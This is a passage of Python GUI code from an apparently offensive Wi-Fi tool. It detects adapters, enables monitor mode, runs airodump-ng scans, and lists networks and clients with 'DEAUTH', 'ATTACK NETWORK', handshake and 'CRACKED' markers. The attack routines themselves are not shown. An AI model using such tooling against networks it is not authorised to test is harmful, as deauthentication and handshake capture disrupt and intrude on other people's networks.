            ctk.CTkButton(center, text="▶ START SCAN", width=220, height=45, font=("Consolas", 15, "bold"), fg_color=ACCENT, text_color=DIM, hover_color="#00cc33", command=self.start_scan).pack(pady=10)

    def get_detected_interfaces(self):
        try:
            interfaces = [iface for iface in get_usable_network_interfaces() if iface["wireless"]]
            for iface in interfaces:
                try:
                    iface["mode"] = get_interface_mode(iface["name"])
                except ValueError:
                    iface["mode"] = "unknown"
            return interfaces
        except (OSError, subprocess.SubprocessError, ValueError) as exc:
            raise RuntimeError(f"{type(exc).__name__}: {exc}") from exc

    def refresh_available_chips(self):
        if self._chip_modal is not None and self._chip_modal.winfo_exists():
            self._chip_modal.deiconify()
            self._chip_modal.focus_force()
            self._chip_modal.update_idletasks()
            self._show_interface_modal_loading(self._chip_modal)
            worker = threading.Thread(target=self._scan_interfaces_for_modal, args=(self._chip_modal,), daemon=True)
            worker.start()
            return
        self.open_interface_modal()

    def _show_interface_modal_loading(self, modal):
        for child in list(modal.winfo_children()):
            child.destroy()

        ctk.CTkLabel(modal, text="┌─ SCANNING FOR WIRELESS INTERFACES ─┐", font=("Consolas", 16, "bold"), text_color=ACCENT).pack(pady=18)
        ctk.CTkLabel(modal, text="Detecting adapters...", font=("Consolas", 12), text_color="#aaa").pack(pady=12)
        ctk.CTkProgressBar(modal, mode="indeterminate", width=500).pack(pady=(0, 20))
        progress = modal.winfo_children()[-1]
        progress.start()

        btn_row = ctk.CTkFrame(modal, fg_color="transparent")
        btn_row.pack(pady=10)
        ctk.CTkButton(btn_row, text="✕ CLOSE", width=120, height=35, font=("Consolas", 13, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=modal.destroy).pack(side="left", padx=10)

    def _scan_interfaces_for_modal(self, modal):
        try:
            interfaces = self.get_detected_interfaces()
            error = None
        except RuntimeError as exc:
            interfaces = []
            error = str(exc)

        if modal.winfo_exists():
            self.after(0, lambda: self._populate_interface_modal(modal, interfaces=interfaces, error=error))

    def _populate_interface_modal(self, modal, interfaces=None, error=None):
        if interfaces is None:
            self._show_interface_modal_loading(modal)
            return

        for child in list(modal.winfo_children()):
            child.destroy()

        ctk.CTkLabel(modal, text="┌─ SELECT WIRELESS INTERFACE(S) ─┐", font=("Consolas", 16, "bold"), text_color=ACCENT).pack(pady=15)

        refresh_btn = ctk.CTkButton(modal, text="⟳ REFRESH CHIPS", width=170, height=30, font=("Consolas", 11, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=lambda: self.refresh_available_chips())
        refresh_btn.pack(pady=(0, 8))

        if error:
            ctk.CTkLabel(modal, text=f"Detection error: {error}", font=("Consolas", 10), text_color="#ff6666").pack(pady=(0, 8))

        canvas = ctk.CTkScrollableFrame(modal, fg_color="transparent")
        canvas.pack(fill="both", expand=True, padx=15, pady=5)

        checks = []
        if not interfaces:
            ctk.CTkLabel(canvas, text="No wireless network interfaces detected.\nPlug in a Wi‑Fi adapter and click Refresh Chips.", font=("Consolas", 12), text_color="#aaa", justify="center").pack(pady=25)
        else:
            for iface in interfaces:
                row = ctk.CTkFrame(canvas, fg_color=PANEL, corner_radius=6, height=110)
                row.pack(fill="x", pady=5)
                row.pack_propagate(False)

                var = ctk.BooleanVar(value=any(s["name"] == iface["name"] for s in self.selected_interfaces))
                cb = ctk.CTkCheckBox(row, variable=var, text="", width=30, height=30, fg_color=ACCENT, checkmark_color=DIM)
                cb.pack(side="left", padx=15, pady=15)

                info = ctk.CTkFrame(row, fg_color="transparent")
                info.pack(side="left", fill="both", expand=True, padx=10, pady=8)

                name_row = ctk.CTkFrame(info, fg_color="transparent")
                name_row.pack(fill="x")

                ctk.CTkLabel(name_row, text=f"{iface['name']}  |  MODE: {iface['mode']}", font=("Consolas", 16, "bold"), text_color=ACCENT).pack(side="left")

                usb = iface["usb"]
                adapter = " ".join(part for part in (usb["manufacturer"], usb["product"]) if part) if usb else (iface["driver"] or "Built-in wireless adapter")
                ctk.CTkLabel(info, text=f"{adapter}  |  {iface['mac'] or 'MAC unknown'}  |  Driver: {iface['driver'] or 'unknown'}", font=("Consolas", 10), text_color="#aaa").pack(anchor="w", pady=(2, 0))

                usb_text = f"USB ID: {usb['vendor_id']}:{usb['product_id']}" if usb else "Non-USB adapter"
                ip_text = ", ".join(iface["ipv4"]) or "no IPv4 address"
                ctk.CTkLabel(info, text=f"{usb_text}  |  State: {iface['state']}  |  IPv4: {ip_text}", font=("Consolas", 10), text_color="#888").pack(anchor="w", pady=(2, 0))

                checks.append((iface, var))

        btn_row = ctk.CTkFrame(modal, fg_color="transparent")
        btn_row.pack(pady=15)

        def confirm_selection():
            self.selected_interfaces = [iface for iface, var in checks if var.get()]
            for iface in self.selected_interfaces:
                iface_name = iface["name"]
                mode = (iface.get("mode") or "unknown").lower()
                self._interface_state_cache[iface_name] = mode
                if mode == "monitor":
                    self.monitor_interfaces.setdefault(iface_name, {"original": iface_name, "monitor": iface_name})
            modal.destroy()
            self._chip_modal = None
            self.after_idle(self.update_interface_display)
            self.detail_text.delete("0.0", "end")
            self.detail_text.insert("0.0", f"┌─ INTERFACE SELECTED ─┐\n\n")
            for i in self.selected_interfaces:
                usb = i["usb"]
                adapter = " ".join(part for part in (usb["manufacturer"], usb["product"]) if part) if usb else (i["driver"] or "Built-in wireless adapter")
                self.detail_text.insert("end", f"  {i['name']} [{adapter}]\n")
                self.detail_text.insert("end", f"  MAC: {i['mac'] or 'unknown'}\n")
                self.detail_text.insert("end", f"  Driver: {i['driver'] or 'unknown'}\n")
                self.detail_text.insert("end", f"  IPv4: {', '.join(i['ipv4']) or 'none'}\n\n")
            self.detail_text.insert("end", "─ Ready. Click ENABLE MONITOR, then START SCAN. ─\n")
            self.after_idle(self.show_home)

        ctk.CTkButton(btn_row, text="✓ CONFIRM", width=200, height=35, font=("Consolas", 13, "bold"), fg_color=ACCENT, text_color=DIM, hover_color="#00cc33", command=confirm_selection).pack(side="left", padx=10)
        ctk.CTkButton(btn_row, text="✕ CANCEL", width=120, height=35, font=("Consolas", 13, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=lambda: (modal.destroy(), setattr(self, "_chip_modal", None))).pack(side="left", padx=10)

    def open_interface_modal(self):
        modal = ctk.CTkToplevel(self)
        modal.title("Select WiFi Interface")
        modal.geometry("750x600")
        modal.configure(fg_color=DIM)
        modal.transient(self)
        modal.grab_set()
        modal.protocol("WM_DELETE_WINDOW", lambda: (modal.destroy(), setattr(self, "_chip_modal", None)))
        self._chip_modal = modal

        self._show_interface_modal_loading(modal)
        threading.Thread(target=self._scan_interfaces_for_modal, args=(modal,), daemon=True).start()

    def update_interface_display(self):
        if self.selected_interfaces:
            names = []
            for iface in self.selected_interfaces:
                iface_name = iface["name"]
                mode = self._interface_state_cache.get(iface_name, (iface.get("mode") or "unknown").lower())
                if iface_name in self.monitor_interfaces:
                    mode = "monitor"
                names.append(f"{iface_name} [{iface['driver'] or 'wireless'}] {mode}")
            self.iface_label.configure(text=f"● {', '.join(names)}", text_color=ACCENT)
            self.btn_scan.configure(fg_color=ACCENT, text_color=DIM)
        else:
            self.iface_label.configure(text="● NO INTERFACE SELECTED", text_color="#ffaa00")
            self.btn_scan.configure(fg_color=BORDER, text_color=ACCENT)

        for widget in self.interface_actions.winfo_children():
            widget.destroy()
        for iface in self.selected_interfaces:
            iface_name = iface["name"]
            has_monitor = iface_name in self.monitor_interfaces
            if has_monitor:
                ctk.CTkButton(self.interface_actions, text=f"DISABLE MONITOR {iface_name}", width=180, height=30, font=("Consolas", 10, "bold"), fg_color="#ff4444", text_color=DIM, hover_color="#cc0000", command=lambda s=iface: self.stop_monitor_mode(s)).pack(side="left", padx=3)
            else:
                ctk.CTkButton(self.interface_actions, text=f"ENABLE MONITOR {iface_name}", width=170, height=30, font=("Consolas", 10, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=lambda s=iface: self.initialize_monitor_mode(s)).pack(side="left", padx=3)

    def _show_monitor_required_popup(self):
        popup = ctk.CTkToplevel(self)
        popup.title("Monitor Mode Required")
        popup.geometry("420x220")
        popup.configure(fg_color=DIM)
        popup.transient(self)
        popup.grab_set()

        ctk.CTkLabel(popup, text="Monitor mode is not enabled yet.", font=("Consolas", 15, "bold"), text_color="#ffaa00").pack(pady=(20, 8))
        ctk.CTkLabel(
            popup,
            text="Start with your selected adapter and enable monitor mode before scanning.",
            font=("Consolas", 11),
            text_color="#ddd",
            justify="center",
            wraplength=360,
        ).pack(padx=20, pady=(0, 16))

        target = next((iface for iface in self.selected_interfaces if iface["name"] not in self.monitor_interfaces), None)

        def enable_and_close():
            if target:
                self.initialize_monitor_mode(target, start_scan_after=True)
            popup.destroy()

        btn_row = ctk.CTkFrame(popup, fg_color="transparent")
        btn_row.pack(pady=(0, 12))
        ctk.CTkButton(btn_row, text="ENABLE MONITOR", width=180, height=36, font=("Consolas", 12, "bold"), fg_color=ACCENT, text_color=DIM, hover_color="#00cc33", command=enable_and_close).pack(side="left", padx=8)
        ctk.CTkButton(btn_row, text="CANCEL", width=110, height=36, font=("Consolas", 12, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=popup.destroy).pack(side="left", padx=8)

    def start_scan(self):
        if not self.selected_interfaces:
            self.open_interface_modal()
            return

        if not self._check_airodump():
            self.detail_text.delete("0.0", "end")
            self.detail_text.insert("0.0", "⚠ ERROR: airodump-ng not found.\n")
            self.detail_text.insert("end", "Install with: sudo apt install aircrack-ng\n")
            return

        scan_iface = self._get_scan_interface()
        if not scan_iface:
            self.detail_text.delete("0.0", "end")
            self.detail_text.insert("0.0", "⚠ ERROR: No interface available for scanning.\n")
            return

        monitor_ready = [i for i in self.selected_interfaces if i["name"] in self.monitor_interfaces]
        if not monitor_ready:
            self.detail_text.delete("0.0", "end")
            self.detail_text.insert("0.0", "⚠ MONITOR MODE REQUIRED\n")
            self.detail_text.insert("end", "Enable monitor mode before starting a scan.\n")
            self._show_monitor_required_popup()
            return

        # Clear real data
        self.real_networks = []
        self.real_devices = []

        # Start airodump-ng
        self.detail_text.delete("0.0", "end")
        self.detail_text.insert("0.0", f"┌─ STARTING SCAN ─┐\n\n")
        self.detail_text.insert("end", f"Interface: {scan_iface}\n")
        self.detail_text.insert("end", f"Launching: airodump-ng -w /tmp/netscan --output-format csv {scan_iface}\n\n")

        if self._start_airodump(scan_iface):
            self.detail_text.insert("end", "✓ airodump-ng started (PID {self.airodump_proc.pid})\n")
        else:
            self.detail_text.insert("end", "⚠ Failed to start airodump-ng.\n")
            return

        self.scanning = True
        self.scan_complete = False
        self.scan_start_time = time.time()
        self.scan_networks_found = 0
        self.scan_devices_found = 0
        self.scan_packets = 0
        self.btn_scan.configure(text="■ STOP SCAN", fg_color="#ff4444", text_color=DIM)
        self.status_label.configure(text="● SCANNING")
        self.current_page = "networks"

        self.switch_page("networks")
        self._scan_poll_id = self.after(1000, self._refresh_scan_tick)
        self._start_hud_timer()

    def stop_scan(self):
        self.scanning = False
        self.scan_complete = True
        self.btn_scan.configure(text="▶ START SCAN", fg_color=ACCENT if self.selected_interfaces else BORDER, text_color=DIM if self.selected_interfaces else ACCENT)
        self.status_label.configure(text="● IDLE")
        self.scan_popup_active = False
        self._stop_hud_timer()
        if self._scan_poll_id is not None:
            self.after_cancel(self._scan_poll_id)
            self._scan_poll_id = None

        # Kill airodump
        self._stop_airodump()
        self.detail_text.insert("end", "\n─ airodump-ng stopped. ─\n")

        # Final parse
        self._poll_airodump_data()

        for widget in self.content.winfo_children():
            widget.destroy()

        if self.current_page == "networks":
            self.load_networks_page()
        elif self.current_page == "devices":
            self.load_devices_page()

    def _refresh_scan_tick(self):
        if not self.scanning:
            return
        self._poll_airodump_data()
        if self.current_page in {"networks", "devices"}:
            self._refresh_live_scan_view()
        if time.time() - self.scan_start_time >= 30 and not self.scan_popup_active:
            self.scan_popup_active = True
            self.show_scan_complete_popup()
        self._scan_poll_id = self.after(2000, self._refresh_scan_tick)

    def _scan_worker(self):
        start = time.time()
        last_csv_poll = 0

        while self.scanning:
            elapsed = time.time() - start

            # Poll CSV every 2 seconds for real data
            if elapsed - last_csv_poll >= 2.0:
                self._poll_airodump_data()
                last_csv_poll = elapsed

            if elapsed >= 30 and not self.scan_popup_active:
                self.scan_popup_active = True
                self.after(0, self.show_scan_complete_popup)

            time.sleep(0.5)

    def _start_interface_status_poll(self):
        if self._iface_status_timer_id is not None:
            return
        self._poll_interface_status()

    def _interface_status_signature(self):
        state = []
        for iface in self.selected_interfaces:
            name = iface["name"]
            mode = self._interface_state_cache.get(name)
            if name in self.monitor_interfaces:
                mode = "monitor"
            state.append((name, mode or (iface.get("mode") or "unknown").lower()))
        return tuple(state)

    def _poll_interface_status(self):
        if getattr(self, "_interface_status_worker_running", False):
            self._iface_status_timer_id = self.after(3000, self._poll_interface_status)
            return
        self._interface_status_worker_running = True
        threading.Thread(target=self._poll_interface_status_worker, daemon=True).start()

    def _poll_interface_status_worker(self):
        try:
            detected = self.get_detected_interfaces()
            error = None
        except RuntimeError as exc:
            detected = []
            error = str(exc)
        self.after(0, lambda: self._apply_interface_status_poll(detected, error))

    def _apply_interface_status_poll(self, detected, error=None):
        self._interface_status_worker_running = False
        active_names = {iface["name"] for iface in detected}

        for iface in detected:
            iface_name = iface["name"]
            mode = (iface.get("mode") or "unknown").lower()
            self._interface_state_cache[iface_name] = mode
            if mode == "monitor":
                self.monitor_interfaces.setdefault(iface_name, {"original": iface_name, "monitor": iface_name})
            elif not getattr(self, "_monitor_action_running", False):
                self.monitor_interfaces.pop(iface_name, None)

        detected_by_name = {iface["name"]: iface for iface in detected}
        self.selected_interfaces = [detected_by_name.get(iface["name"], iface) for iface in self.selected_interfaces if iface["name"] in active_names]
        for old_name in list(self.monitor_interfaces.keys()):
            if old_name not in active_names:
                self.monitor_interfaces.pop(old_name, None)

        signature = self._interface_status_signature()
        if signature != self._last_interface_status:
            self._last_interface_status = signature
            self.update_interface_display()
        self._iface_status_timer_id = self.after(3000, self._poll_interface_status)

    def _stop_interface_status_poll(self):
        if self._iface_status_timer_id is not None:
            self.after_cancel(self._iface_status_timer_id)
            self._iface_status_timer_id = None

    def _start_hud_timer(self):
        self._update_hud_now()
        if self.scanning:
            self._hud_timer_id = self.after(500, self._start_hud_timer)

    def _stop_hud_timer(self):
        if self._hud_timer_id:
            self.after_cancel(self._hud_timer_id)
            self._hud_timer_id = None

    def _update_hud_now(self):
        if not self.scanning:
            return
        hud_label = self._find_hud_label()
        if hud_label:
            elapsed = int(time.time() - self.scan_start_time)
            hud_label.configure(
                text=f"⏱ {elapsed}s  |  📡 {self.scan_networks_found} nets  |  📱 {self.scan_devices_found} devices  |  📦 {self.scan_packets} pkts"
            )

    def _find_hud_label(self):
        try:
            for child in self.content.winfo_children():
                if isinstance(child, ctk.CTkFrame):
                    for sub in child.winfo_children():
                        if isinstance(sub, ctk.CTkLabel):
                            text = sub.cget("text")
                            if text.startswith("⏱") or text.startswith("●"):
                                return sub
        except Exception:
            pass
        return None

    def show_scan_complete_popup(self):
        popup = ctk.CTkToplevel(self)
        popup.title("Scan Complete")
        popup.geometry("450x280")
        popup.configure(fg_color=DIM)
        popup.transient(self)
        popup.grab_set()

        ctk.CTkLabel(popup, text="┌─ SCAN COMPLETE ─┐", font=("Consolas", 18, "bold"), text_color=ACCENT).pack(pady=20)

        elapsed = int(time.time() - self.scan_start_time)
        ctk.CTkLabel(popup, text=f"Scan ran for {elapsed} seconds.", font=("Consolas", 12), text_color="#ccc").pack(pady=5)
        ctk.CTkLabel(popup, text=f"Found {self.scan_networks_found} networks, {self.scan_devices_found} devices.", font=("Consolas", 12), text_color="#ccc").pack(pady=5)
        ctk.CTkLabel(popup, text=f"{self.scan_packets} packets captured.", font=("Consolas", 12), text_color="#ccc").pack(pady=(5, 15))

        countdown_label = ctk.CTkLabel(popup, text="Auto-stopping in 5 seconds...", font=("Consolas", 11), text_color="#ffaa00")
        countdown_label.pack(pady=5)

        btn_row = ctk.CTkFrame(popup, fg_color="transparent")
        btn_row.pack(pady=15)

        countdown_state = {"active": True, "cancel": threading.Event()}

        def cancel_countdown():
            countdown_state["active"] = False
            countdown_state["cancel"].set()

        def do_stop():
            if not countdown_state["active"]:
                return
            cancel_countdown()
            self.scan_popup_active = False
            self.stop_scan()
            if popup.winfo_exists():
                popup.destroy()

        def do_continue():
            cancel_countdown()
            self.scan_popup_active = False
            self.scan_start_time = time.time() - 25
            if popup.winfo_exists():
                popup.destroy()

        ctk.CTkButton(btn_row, text="■ STOP SCAN", width=140, height=35, font=("Consolas", 12, "bold"), fg_color="#ff4444", text_color=DIM, hover_color="#cc0000", command=do_stop).pack(side="left", padx=10)
        ctk.CTkButton(btn_row, text="▶ CONTINUE SCANNING", width=180, height=35, font=("Consolas", 12, "bold"), fg_color=ACCENT, text_color=DIM, hover_color="#00cc33", command=do_continue).pack(side="left", padx=10)

        def countdown_ui_update(seconds):
            if not countdown_state["active"]:
                return
            if not popup.winfo_exists():
                return
            if seconds > 0:
                countdown_label.configure(text=f"Auto-stopping in {seconds} seconds...")

        def countdown_worker():
            for remaining in (4, 3, 2, 1):
                if countdown_state["cancel"].wait(1.0):
                    return
                if not countdown_state["active"]:
                    return
                popup.after(0, lambda n=remaining: countdown_ui_update(n))

            if countdown_state["cancel"].wait(1.0):
                return
            if not countdown_state["active"]:
                return

            def final_stop():
                if not countdown_state["active"]:
                    return
                if popup.winfo_exists():
                    countdown_label.configure(text="Auto-stopping now...")
                popup.after(100, do_stop)

            popup.after(0, final_stop)

        popup.protocol("WM_DELETE_WINDOW", do_continue)
        threading.Thread(target=countdown_worker, daemon=True).start()

    def switch_page(self, page):
        self.current_page = page
        for widget in self.content.winfo_children():
            widget.destroy()

        for btn in [self.btn_networks, self.btn_devices, self.btn_captures, self.btn_test, self.btn_select_chip]:
            btn.configure(fg_color=BORDER, text_color=ACCENT)

        if page == "home":
            self.show_home()
        elif page == "networks":
            self.btn_networks.configure(fg_color=ACCENT, text_color=DIM)
            if self.scanning or self.scan_complete:
                self.load_networks_page()
            else:
                self.show_networks_placeholder()
        elif page == "devices":
            self.btn_devices.configure(fg_color=ACCENT, text_color=DIM)
            if self.scanning or self.scan_complete:
                self.load_devices_page()
            else:
                self.show_devices_placeholder()
        elif page == "captures":
            self.btn_captures.configure(fg_color=ACCENT, text_color=DIM)
            self.load_captures_page()
        elif page == "test":
            self.btn_test.configure(fg_color=ACCENT, text_color=DIM)
            self.show_test_page()

    def show_test_page(self):
        for widget in self.content.winfo_children():
            widget.destroy()

        center = ctk.CTkFrame(self.content, fg_color="transparent")
        center.pack(expand=True, fill="both", padx=40, pady=30)

        ctk.CTkLabel(center, text="┌─ MONITOR MODE ANIMATION TEST ─┐", font=("Consolas", 18, "bold"), text_color=ACCENT).pack(pady=(10, 25))

        visual = ctk.CTkFrame(center, fg_color=PANEL, corner_radius=12, width=430, height=220)
        visual.pack(pady=(0, 20))
        visual.pack_propagate(False)

        signal_label = ctk.CTkLabel(visual, text="◉", font=("Consolas", 70, "bold"), text_color="#1a3322")
        signal_label.place(relx=0.5, rely=0.42, anchor="center")

        status_label = ctk.CTkLabel(center, text="READY", font=("Consolas", 14, "bold"), text_color="#888")
        status_label.pack(pady=(0, 10))

        progress = ctk.CTkProgressBar(center, width=430, height=12, progress_color=ACCENT, fg_color=BORDER)
        progress.set(0)
        progress.pack(pady=(0, 20))

        test_running = {"value": False}

        def run_animation():
            if test_running["value"]:
                return
            test_running["value"] = True
            start = time.monotonic()

            def tick():
                elapsed = time.monotonic() - start
                fraction = min(1.0, elapsed / 5.0)
                progress.set(fraction)

                if fraction < 0.25:
                    status_label.configure(text="SCANNING ADAPTER...", text_color="#ffaa00")
                    signal_label.configure(text="○", text_color="#1a3322")
                elif fraction < 0.50:
                    status_label.configure(text="CONFIGURING WIRELESS MODE...", text_color="#ffaa00")
                    signal_label.configure(text="◌", text_color=ACCENT)
                elif fraction < 0.75:
                    status_label.configure(text="ACTIVATING MONITOR CHANNELS...", text_color=ACCENT)
                    signal_label.configure(text="◉", text_color="#00cc33")
                elif fraction < 1.0:
                    status_label.configure(text="VERIFYING INTERFACE STATE...", text_color=ACCENT)
                    signal_label.configure(text="◉", text_color=ACCENT)
                else:
                    status_label.configure(text="✓ FAKE MONITOR MODE ACTIVE", text_color=ACCENT)
                    signal_label.configure(text="◎", text_color=ACCENT)
                    test_running["value"] = False
                    test_button.configure(text="TEST AGAIN", fg_color=BORDER, text_color=ACCENT)
                    return

                center.after(100, tick)

            tick()

        test_button = ctk.CTkButton(center, text="▶ TEST 5-SECOND ANIMATION", width=260, height=42, font=("Consolas", 12, "bold"), fg_color=ACCENT, text_color=DIM, hover_color="#00cc33", command=run_animation)
        test_button.pack(pady=5)

    def show_networks_placeholder(self):
        for widget in self.content.winfo_children():
            widget.destroy()

        hud = ctk.CTkFrame(self.content, fg_color=BORDER, corner_radius=6, height=35)
        hud.pack(fill="x", padx=10, pady=(10, 5))
        hud.pack_propagate(False)

        ctk.CTkLabel(hud, text="⏱ 0s  |  📡 0 nets  |  📱 0 devices  |  📦 0 pkts", font=("Consolas", 12, "bold"), text_color=ACCENT).pack(side="left", padx=15, pady=5)

        center = ctk.CTkFrame(self.content, fg_color="transparent")
        center.pack(expand=True)

        ctk.CTkLabel(center, text="● SCANNING...", font=("Consolas", 24, "bold"), text_color=ACCENT).pack(pady=20)
        ctk.CTkLabel(center, text="airodump-ng is capturing...\nReal networks will appear here.", font=("Consolas", 14), text_color="#888", justify="center").pack(pady=10)

    def show_devices_placeholder(self):
        for widget in self.content.winfo_children():
            widget.destroy()

        hud = ctk.CTkFrame(self.content, fg_color=BORDER, corner_radius=6, height=35)
        hud.pack(fill="x", padx=10, pady=(10, 5))
        hud.pack_propagate(False)

        ctk.CTkLabel(hud, text="⏱ 0s  |  📡 0 nets  |  📱 0 devices  |  📦 0 pkts", font=("Consolas", 12, "bold"), text_color=ACCENT).pack(side="left", padx=15, pady=5)

        center = ctk.CTkFrame(self.content, fg_color="transparent")
        center.pack(expand=True)

        ctk.CTkLabel(center, text="● SCANNING...", font=("Consolas", 24, "bold"), text_color=ACCENT).pack(pady=20)
        ctk.CTkLabel(center, text="Discovering devices...\nWaiting for network scan to complete.", font=("Consolas", 14), text_color="#888", justify="center").pack(pady=10)

    def load_networks_page(self):
        self.detail_text.delete("0.0", "end")
        self.detail_text.insert("0.0", "Scan complete. Real networks discovered:\n\n")

        networks = self.real_networks if self.real_networks else []

        if not networks:
            self.detail_text.insert("end", "No networks found. Try scanning longer or check monitor mode.\n")
            center = ctk.CTkFrame(self.content, fg_color="transparent")
            center.pack(expand=True)
            ctk.CTkLabel(center, text="No networks found", font=("Consolas", 18), text_color="#666").pack(pady=40)
            return

        groups = {}
        for n in networks:
            ssid = n["ssid"]
            if ssid not in groups:
                groups[ssid] = []
            groups[ssid].append(n)

        canvas = ctk.CTkScrollableFrame(self.content, fg_color="transparent")
        canvas.pack(fill="both", expand=True, padx=10, pady=10)

        header = ctk.CTkFrame(canvas, fg_color=PANEL, corner_radius=6, height=34)
        header.pack(fill="x", pady=(0, 6))
        header.pack_propagate(False)
        for idx, (text, width) in enumerate([
            ("SSID", 26),
            ("BSSID", 18),
            ("CH", 5),
            ("SEC", 16),
            ("CLIENTS", 8),
            ("RISK", 8),
        ]):
            ctk.CTkLabel(header, text=text, width=width, anchor="w", font=("Consolas", 10, "bold"), text_color=ACCENT).grid(row=0, column=idx, sticky="w", padx=(12 if idx == 0 else 10, 0))
        for col in range(6):
            header.grid_columnconfigure(col, weight=0)

        for ssid, nets in groups.items():
            sorted_nets = sorted(nets, key=lambda x: x["signal"], reverse=True)

            header_frame = ctk.CTkFrame(canvas, fg_color=BORDER, corner_radius=6, height=40)
            header_frame.pack(fill="x", pady=(0, 5))
            header_frame.pack_propagate(False)

            ctk.CTkLabel(header_frame, text=f"▸ {ssid}  ({len(nets)} AP{'s' if len(nets)>1 else ''})", font=("Consolas", 15, "bold"), text_color=ACCENT).pack(side="left", padx=15, pady=8)

            total_clients = sum(n["clients"] for n in nets)
            ctk.CTkLabel(header_frame, text=f"👥 {total_clients} clients", font=("Consolas", 11), text_color="#888").pack(side="right", padx=15, pady=8)

            for i, net in enumerate(sorted_nets):
                row = ctk.CTkFrame(canvas, fg_color=DIM, corner_radius=4, height=55)
                row.pack(fill="x", padx=(20, 0), pady=2)
                row.pack_propagate(False)
                for col in range(9):
                    row.grid_columnconfigure(col, weight=0)
                row.grid_columnconfigure(8, weight=1)

                vuln_color = {"High": "#ff4444", "Medium": "#ffaa00", "Low": "#00ff41", "Very Low": "#888888"}.get(net["vuln"], ACCENT)

                ctk.CTkLabel(row, text=f"{ssid[:24]:24}", width=26, anchor="w", font=("Consolas", 11), text_color="#ccc").grid(row=0, column=0, sticky="w", padx=(10, 0), pady=15)
                ctk.CTkLabel(row, text=f"{net['bssid']}", width=18, anchor="w", font=("Consolas", 11), text_color="#ccc").grid(row=0, column=1, sticky="w", padx=(14, 0), pady=15)
                ctk.CTkLabel(row, text=f"{net['channel']:2d}", width=5, anchor="w", font=("Consolas", 11), text_color="#ccc").grid(row=0, column=2, sticky="w", padx=(10, 0), pady=15)
                ctk.CTkLabel(row, text=f"{net['security'][:16]:16}", width=16, anchor="w", font=("Consolas", 11), text_color="#ccc").grid(row=0, column=3, sticky="w", padx=(10, 0), pady=15)
                ctk.CTkLabel(row, text=f"{net['clients']}", width=8, anchor="w", font=("Consolas", 11), text_color="#ccc").grid(row=0, column=4, sticky="w", padx=(10, 0), pady=15)
                ctk.CTkLabel(row, text=f"{net['vuln']}", width=8, anchor="w", font=("Consolas", 10, "bold"), text_color=vuln_color).grid(row=0, column=5, sticky="w", padx=(10, 0), pady=15)

                ctk.CTkButton(row, text="VIEW ▶", width=70, height=28, font=("Consolas", 11, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=lambda n=net: self.view_network(n)).grid(row=0, column=6, sticky="e", padx=(10, 4), pady=13)
                ctk.CTkButton(row, text="DEAUTH", width=70, height=28, font=("Consolas", 11, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=lambda n=net: self.launch_attack(n)).grid(row=0, column=7, sticky="e", padx=(0, 4), pady=13)

                if net.get("cracked"):
                    ctk.CTkLabel(row, text="◆ CRACKED", font=("Consolas", 10, "bold"), text_color="#00ff41").grid(row=0, column=8, sticky="e", padx=(0, 8), pady=15)
                elif net.get("handshake"):
                    ctk.CTkLabel(row, text="◆ HANDSHAKE", font=("Consolas", 10, "bold"), text_color="#ffaa00").grid(row=0, column=8, sticky="e", padx=(0, 8), pady=15)

    def _truncate_vendor(self, vendor, max_len=18):
        vendor = (vendor or "Unknown").strip()
        if len(vendor) <= max_len:
            return vendor
        return vendor[: max_len - 3].rstrip() + "..."

    def _compact_device_text(self, dev, compact=True):
        base = f"{dev['mac']}  {dev['ip']:16s}  {dev['type']:14s}  {dev['manufacturer']:10s}  {dev['active']:10s}  {dev['network']}"
        if not compact or len(base) <= 110:
            return base
        return base[:107].rstrip() + "..."

    def view_network(self, net):
        self.detail_text.delete("0.0", "end")
        self.detail_text.insert("0.0", f"┌─ TARGET: {net['ssid']} ─┐\n\n")
        for k, v in [("BSSID", net['bssid']), ("Channel", net['channel']), ("Signal", f"{net['signal']} dBm"), ("Security", net['security']), ("Clients", net['clients']), ("Vuln", net['vuln'])]:
            self.detail_text.insert("end", f"{k}: {v}\n")
        self.detail_text.insert("end", f"\nDeauth: {'Available' if 'WPA' in net.get('security','') else 'Blocked'}\n")

        for widget in self.content.winfo_children():
            widget.destroy()

        detail_frame = ctk.CTkFrame(self.content, fg_color="transparent")
        detail_frame.pack(fill="both", expand=True, padx=10, pady=10)

        ctk.CTkLabel(detail_frame, text=f"┌─ SCANNING: {net['ssid']} ({net['bssid'][-5:]}) ─┐", font=("Consolas", 16, "bold"), text_color=ACCENT).pack(pady=(10, 5))

        scan_iface = self._get_scan_interface() or "wlan0mon"
        ctk.CTkLabel(detail_frame, text=f"airodump-ng {scan_iface} --bssid {net['bssid']} -c {net['channel']}", font=("Consolas", 11), text_color="#888").pack(pady=(0, 10))

        btn_row = ctk.CTkFrame(detail_frame, fg_color="transparent")
        btn_row.pack(pady=5)

        ctk.CTkButton(btn_row, text="⚡ ATTACK NETWORK", width=180, height=35, font=("Consolas", 12, "bold"), fg_color=ACCENT, text_color=DIM, hover_color="#00cc33", command=lambda: self.launch_attack(net)).pack(side="left", padx=10)
        ctk.CTkButton(btn_row, text="◀ BACK", width=100, height=35, font=("Consolas", 12, "bold"), fg_color=BORDER, text_color=ACCENT, hover_color="#1a4d2e", command=lambda: self.switch_page("networks")).pack(side="left", padx=10)

        self.target_device_list = ctk.CTkScrollableFrame(detail_frame, fg_color=DIM, corner_radius=6)
        self.target_device_list.pack(fill="both", expand=True, pady=10)

        devices = [d for d in self.real_devices if d["bssid"] == net["bssid"]]
        if not devices:
            ctk.CTkLabel(self.target_device_list, text="  No devices found", font=("Consolas", 11), text_color="#666").pack(pady=20)
        else:
            header = ctk.CTkFrame(self.target_device_list, fg_color=PANEL, corner_radius=6, height=34)
            header.pack(fill="x", pady=(0, 4))
            header.pack_propagate(False)
            for idx, (text, width) in enumerate([
                ("MAC", 18),
                ("WIFI", 22),
                ("VENDOR", 18),
                ("VULN", 10),
            ]):
                ctk.CTkLabel(header, text=text, width=width, anchor="w", font=("Consolas", 10, "bold"), text_color=ACCENT).grid(row=0, column=idx, sticky="w", padx=(10 if idx == 0 else 12, 0))
            for col in range(4):
                header.grid_columnconfigure(col, weight=0)

